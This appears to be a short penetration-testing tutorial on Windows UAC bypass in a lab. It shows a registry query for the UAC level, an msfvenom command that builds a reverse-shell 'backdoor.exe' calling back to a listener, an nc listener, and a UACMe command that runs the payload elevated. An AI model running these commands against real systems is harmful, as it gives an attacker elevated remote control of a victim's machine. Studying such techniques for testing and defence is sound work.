---
description: Check the Windows UAC level and validate UAC bypass behavior in an authorized lab.
icon: user-shield
hidden: true
noIndex: true
noRobotsIndex: true
tags:
  - uac-bypass
  - windows-privilege-escalation
  - uacme
layout:
  tags:
    visible: false
---

# UAC Bypass

User Account Control limits automatic elevation for administrative actions. A UAC bypass is useful only when the current user already has a filtered administrator token or the host has a weak elevation configuration.

## Check the UAC Level

```powershell
(Get-ItemProperty -Path "HKLM:/SOFTWARE/Microsoft/Windows/CurrentVersion/Policies/System").ConsentPromptBehaviorAdmin
```

Common values:

| Value | Meaning |
| ----- | ------- |
| `0` | No UAC prompt |
| `1` | Silent elevation depending on context |
| `2` | Standard prompt |
| `5` | Stricter prompt behavior |

<figure><img src="../../.gitbook/assets/image (609).png" alt="UAC registry policy query"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (610).png" alt="UAC policy value result" width="563"><figcaption></figcaption></figure>

## Prepare a Lab Payload

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.5.2 LPORT=1234 -f exe -o backdoor.exe
```

```bash
rlwrap nc -nlvp 1234
```

## Execute with UACMe

{% embed url="https://github.com/hfiref0x/UACME" %}

```powershell
./Akagi64.exe 23 C:/Temp/backdoor.exe
```

<figure><img src="../../.gitbook/assets/image (611).png" alt="UACMe execution in a Windows lab"><figcaption></figcaption></figure>

## Key Points

* A UAC bypass is not a true escalation from a standard user.
* Confirm the UAC level and token context before testing.
* Remediate with strict UAC settings and by avoiding exposed administrator sessions.
